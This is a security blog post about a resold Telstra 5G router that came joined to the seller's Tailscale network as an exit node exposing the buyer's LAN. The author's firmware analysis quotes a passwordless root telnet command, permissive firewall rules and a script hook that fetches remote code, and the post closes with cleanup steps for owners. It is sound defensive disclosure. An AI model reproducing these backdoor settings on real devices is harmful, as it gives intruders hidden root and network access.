---
title: My second-hand 5G router came with a Tailscale backdoor named after me
link: https://blog.euhe.eu/posts/second-hand-router-backdoor/
source: lobste-rs
published: 2026-12-05T13:59:52Z
updated: 2026-12-05T13:59:52Z
first_seen: 2026-12-06T00:53:44.837535967Z
authors:
- blog.euhe.eu via mtlynch
labels:
- security
summary: Comments
content: extracted
html: 2026-12-05-my-second-hand-5g-router-came-with-a-tailscale-backdoor.html
---

Late November 2026, I bought a used 5G router off [Bazoš.cz](https://www.bazos.cz/). When it showed up, I SSH’d in to see what was running and noticed it was already connected to someone else’s [Tailscale](https://tailscale.com/) network — configured as an **exit node**, advertising my **home LAN** (`192.168.1.0/24`) as a subnet route, with key expiry turned off. The machine name in that tailnet was `telstra-black-` followed by my surname.

The node was created on 25 November at 13:59 Czech time. That’s the day I first messaged the seller on Bazoš, a full day before we even agreed on the sale.

Here’s what happened, what else was hiding in the firmware (including a passwordless root shell listening on every interface), and how to check yours if you bought one of these. [Part 2](https://blog.euhe.eu/posts/telstra-5g-modem-2-linux-6-12/) covers nuking all of it and porting Linux 6.12 + OpenWrt 25.12 to the board.

## The router

The **Telstra 5G Modem 2** (Arcadyan AW1000 Ultra) is an Australian carrier router built around a MediaTek T750 (MT6890), a Fibocom FG360 5G modem, two MT7915 Wi-Fi 6 radios, a 2.5G WAN port, a 4-port switch, and 16 GB of eMMC. Ex-Telstra units pop up all over Europe as “unlocked” 5G routers, usually flashed with some modified firmware and a local carrier tweak — in my case for O2 Connect.

Under the hood it’s a vendor OpenWrt 19.07.7 on Linux 4.19.190, with root SSH enabled.

## Buying it

I replied to the Bazoš listing on 25 November (the contact form passes your name and email to the seller). The next afternoon we agreed over email on the black “V2” for €160 (~4,000 CZK), *“brand new, under warranty”*, plus 500 CZK for the O2 Connect tweak and an unexplained “backup solution”, shipped via Zásilkovna.

Looking back, one line from his email that afternoon aged pretty badly (translated from Slovak):

> **Seller, 26 Nov 16:37:** \[…\] On request I can set up practically anything else, since the router supports installing all kinds of OpenWrt packages, *from ad blocking to your own VPN running on the router.*

Going by the timestamps on the router itself, a VPN to his network had already been running on it for 27 hours when he wrote that.

He shipped it on 27 November and I picked it up on Monday, 30 November.

## First look

First thing I do on any OpenWrt box is SSH in and grab a full read-only dump — all 52 eMMC partitions via `dd`, verified with SHA-256 against the device. Then I went through what was actually running. In my afternoon notes I jotted down “`tailscale0` interface exists” and moved on because I was deep in partition tables and secure-boot logs. I didn’t look closely at it until that evening.

Here’s what `tailscale status --json` and `tailscale debug prefs` dumped out (tailnet owner and DNS suffix redacted):

```text
BackendState:         Running
CurrentTailnet.Name:  [a Gmail address]
Owner LoginName:      [the same Gmail address]
Self.HostName:        5G_modem_Gen2
Self.DNSName:         telstra-black-[my surname].tail[xxxxxx].ts.net.
Self.TailscaleIPs[0]: 100.88.10.118
Self.Online:          True
Self.Created:         2026-11-25T12:59:03.571039145Z   (13:59:03 Czech time)
Self.AllowedIPs:      100.88.10.118/32, fd7a:115c:a1e0::5e3b:a77/128,
                      192.168.1.0/24, 0.0.0.0/0, ::/0
Self.ExitNodeOption:  True
Self.KeyExpiry:       None

WantRunning:          True
AdvertiseRoutes:      0.0.0.0/0, ::/0, 192.168.1.0/24
AutoUpdate:           Check: true, Apply: true
```

That’s not an accidental leftover test login:

- The router’s own hostname is `5G_modem_Gen2`. Tailscale uses that by default unless the tailnet admin manually renames the node. Someone typed `telstra-black-[my surname]` into the admin panel.
- `AdvertiseRoutes: 192.168.1.0/24` exposes my entire home LAN to the tailnet. Once approved, anything on that tailnet can reach any device in my house.
- `0.0.0.0/0, ::/0` with `ExitNodeOption: True` (and approved) turns my router into an exit node — anyone in that tailnet can route their internet traffic through my SIM and mobile IP.
- `KeyExpiry: None` disables Tailscale’s default 180-day re-auth, so the access never expires.
- `AutoUpdate: Apply: true` makes sure the client keeps itself up to date and doesn’t quietly break months later.

## Timeline

The overlay file timestamps reconstruct 25 November pretty cleanly (Czech time):

| Time             | What happened                                                                                             |
| ---------------- | --------------------------------------------------------------------------------------------------------- |
| 25 Nov           | My Bazoš inquiry reaches the seller, with my name and email                                               |
| 13:49            | Fresh SSH host key generated (`/etc/dropbear/dropbear_rsa_host_key`) — router was reset or freshly set up |
| 13:53            | Tailscale 1.98.2 binary (UPX-packed OpenWrt build) written to `/usr/bin/tailscale` in the overlay         |
| 13:54            | `/etc/config/tailscale` written and enabled at boot (`S80tailscale`)                                      |
| 13:59            | Node joins the tailnet (`Self.Created`)                                                                   |
| 21:53            | Last update to Tailscale’s state file                                                                     |
| 26 Nov afternoon | We agree on the sale over email; he offers to set up “your own VPN running on the router”                 |
| 27 Nov 07:43     | Router still online at the seller’s, refreshes its Tailscale relay map shortly before shipping            |
| 30 Nov 22:01     | I capture the state on my desk: Tailscale still running, node online                                      |

So it was joined to the tailnet and named after me the day I messaged him, before I’d even agreed to buy it. A factory reset would have wiped the login since the state lives in the writable overlay — though Tailscale is also baked into the read-only rootfs on these units, so it’s always sitting right there.

## Not just my router

There were seven other devices in that same tailnet. A few looked like normal personal gear (Android phones, a couple of Windows PCs), and three were routers — all online, all advertising themselves as exit nodes:

- `telstra`
- `openwrt`
- `testra-black-[another surname]`, hostname `5G_modem_Gen2`, created 7 November 2026.

Same model, same naming pattern, and a typo (`testra`) that makes it pretty obvious it was typed by hand. I’m obviously not publishing the other buyer’s surname, but if you bought a black Telstra 5G Modem 2 from a Slovak seller in early November, go check your router.

## Asking the seller

Right after saving the logs, I emailed him asking why Tailscale was installed and named `telstra-black-[my surname]`. Highlights from his replies (translated from Slovak):

> *What? What Tailscale??*
>
> *Firstly, that’s not my email, and secondly, when you write to someone, you say hello first ;-)*
>
> *In the DNS name I see \[my surname\], but not the full name. Next reasonable question? You’d better make sure it keeps working.*

When I replied with the 25 November 13:59 timestamp and asked what it was for, radio silence.

Fair enough, it’s only my surname, not my full name. Just happens to be my surname, on a router I inquired about that exact day, typed by hand into a tailnet where another unit of the exact same model has someone else’s surname on it.

## Was it actually used?

Honestly, I don’t know, and I don’t want to claim more than the logs show:

- System logs on the router don’t track Tailscale logins and didn’t go back to 25 November anyway.
- Firewall counters only covered the 44 minutes since the last reboot. Zero packets went through `ts-forward -i tailscale0` in that window (no LAN or exit-node forwarding). About a dozen packets hit the router itself over `tailscale0`, which can just be normal tailnet chatter.
- Tailscale’s control plane knows if and when the node was used, and only the tailnet owner can see that.

What’s unambiguous is what the config *allowed*: full access to my LAN, full exit-node routing through my mobile connection, and — as it turned out — a root shell with no password.

## The rest of the firmware

At that point I didn’t trust a single byte on the box, so I pulled the backup apart offline. It wasn’t just the seller’s Tailscale setup. These resold units ship with a heavily hacked-up Fibocom/Arcadyan image, and I can’t tell what this seller added versus whoever built the “unlocked” base firmware he flashed.

### Passwordless root on port 23

`/etc/init.d/telnetd` is enabled at boot in the read-only squashfs and launches:

```sh
telnetd -F -l /bin/ash
```

`-l /bin/ash` skips authentication completely — connect to port 23 and you’re root. `netstat` showed it bound to `:::23` (every interface).

So anyone on Wi-Fi gets instant root. Pair that with the Tailscale firewall rules on the same router — the very first rule in `INPUT` jumps to `ts-input`, which accepts everything coming in over `tailscale0`:

```text
-A INPUT -j ts-input
-A ts-input -i tailscale0 -j ACCEPT
```

Anyone on that tailnet could literally run `telnet 100.88.10.118` and drop straight into a root shell. Obviously I didn’t test it from inside their tailnet, it just falls straight out of the rules.

A few other daemons were also bound to all interfaces instead of localhost:

- `atcid` on TCP 17171 (the modem’s AT command daemon, even though its own client only talks to `127.0.0.1`)
- `modem_webapi` on 10240
- two Wi-Fi Alliance test agents (`wfa_dut`) on 8000 and 8080

### A modified kernel with a hidden boot-loop check and licence lock

Both A/B boot slots had a rebuilt kernel dated 20 April 2026. I diffed it function by function against Fibocom’s own kernel source built with the same config, and found three changes:

- **Hidden start check:** right after mounting root, the kernel checks if `/bin/modem_status` exists (never reads it, just checks existence). If it’s missing, the kernel reboots in an infinite loop before userspace starts. Flash clean OpenWrt and you get a boot loop.
- **RSA activation lock:** on boot, the kernel verifies a raw activation blob in `proinfo` tied to the chip serial number. Fail that check and it reboots itself after ~5 minutes — DRM on the reseller’s firmware, enforced in kernel space.
- **Two exported UDP lookup helpers** (the kind transparent proxies hook into) and `/proc/ccci_*` entries showing the lock state.

To be fair, I didn’t find any kernel-level spyware or packet exfiltration — the kernel patches are about locking the firmware to paid units. Four userspace binaries (`modem_status`, `modem_webapi`, `tailscaled`, `xray`) are packed with `HNXYWIFI` stamped in the packer header.

### Remote script hooks

`/etc/init.d/arc_antenna_switch` — supposedly just the script that switches internal/external antennas — had config pointing at a public GitHub repo (`HNXYWIFI/test4`, `back.sh`) to fetch and execute hourly until a cut-off date. On my build `start()` didn’t actually invoke it, and when I checked the repo it just wrote a test file, but the plumbing for remote code execution across every unit is sitting right there. On top of that, `dfota` can run an updater from `/data/delta.zip`, and `1restore` blindly unpacks `/data/sysupgrade.tgz` if present.

### And a pile of random extras

Baked straight into the read-only image:

- OpenClash, PassWall, PassWall2, SSR-Plus, xray, hysteria, kcptun
- WireGuard
- Tailscale + LuCI app (in read-only squashfs, so it survives a factory reset)
- `3ginfo-lite` with web forms to rewrite the IMEI and send raw AT commands
- SMS forwarding
- `adbd` over USB

Most of it wasn’t running, sure, but I don’t want any of that sitting on my router.

There are also some genuinely dangerous stock utilities lying around. `/sbin/firstboot_full` wipes the IMEI and RF calibration partition. Stock A/B `sysupgrade` copies bootloaders and modem firmware across slots. One mount script reformats calibration partitions if mounting throws an error.

And “secure boot” is theater on this board: every signed image uses MediaTek’s default SDK test keys (whose private keys are public), and the boot ROM has `sbc_en = 0` anyway.

## What I did

First I dumped the evidence before changing anything — `tailscale status --json`, prefs without keys, running processes, interfaces, firewall rules, open sockets, overlay file list, and syslog — and hashed them:

```text
a573a427757ed5359d855fdef712189f465728d331d60ccbb72ccb6c0cc4ff59  status.json
cd291f41ec85877d78b7aeb7b5b586b6af1c540c5e814dac7e95b1e7b9a92ffa  settings-no-keys.json
846baf0e304487486d966d7aec608d8c564558d38949bc816c22f0c125f490c6  router-state.txt
74f39fcb456412d449e4098230d06cf6917f595265239c282d6150136ef6116a  overlay-files.txt
```

That same evening I killed Tailscale, disabled `telnetd`, and stopped trusting the firmware completely. Playing whack-a-mole with services on a sketchy reseller image isn’t a real fix, so I wiped everything above the bootloader and replaced it with official OpenWrt 25.12 and my own Linux 6.12 port. Only the minimum vendor blobs the 5G modem actually needs are left. That’s [Part 2](https://blog.euhe.eu/posts/telstra-5g-modem-2-linux-6-12/), and everything’s up on GitHub at [dpusta/telstra-5g-modem-2](https://github.com/dpusta/telstra-5g-modem-2).

## If you bought one of these

SSH into your router and run these:

```sh
# Check for Tailscale or other tunnels
tailscale status 2>/dev/null; ls -la /etc/tailscale /overlay/upper/etc/tailscale 2>/dev/null
ps w | grep -E '[t]ailscale|[z]erotier|[w]ireguard|[f]rp|[x]ray'

# Check for passwordless root telnet on port 23
netstat -tlnp | grep -E ':23 '
ls -la /etc/rc.d/ | grep -i telnet

# Check authorized SSH keys
cat /etc/dropbear/authorized_keys 2>/dev/null
```

If Tailscale is logged in to someone else’s account, save the output first, then lock it down:

```sh
tailscale logout
/etc/init.d/tailscale stop; /etc/init.d/tailscale disable
/etc/init.d/telnetd stop;   /etc/init.d/telnetd disable
passwd
```

That only closes the doors I noticed — the real fix is replacing the firmware. Just read [FINDINGS.md](https://github.com/dpusta/telstra-5g-modem-2/blob/main/docs/FINDINGS.md) before you flash anything: there’s no proven USB unbrick method for this router, and a couple of the stock scripts will happily nuke your IMEI and RF calibration if you touch them.
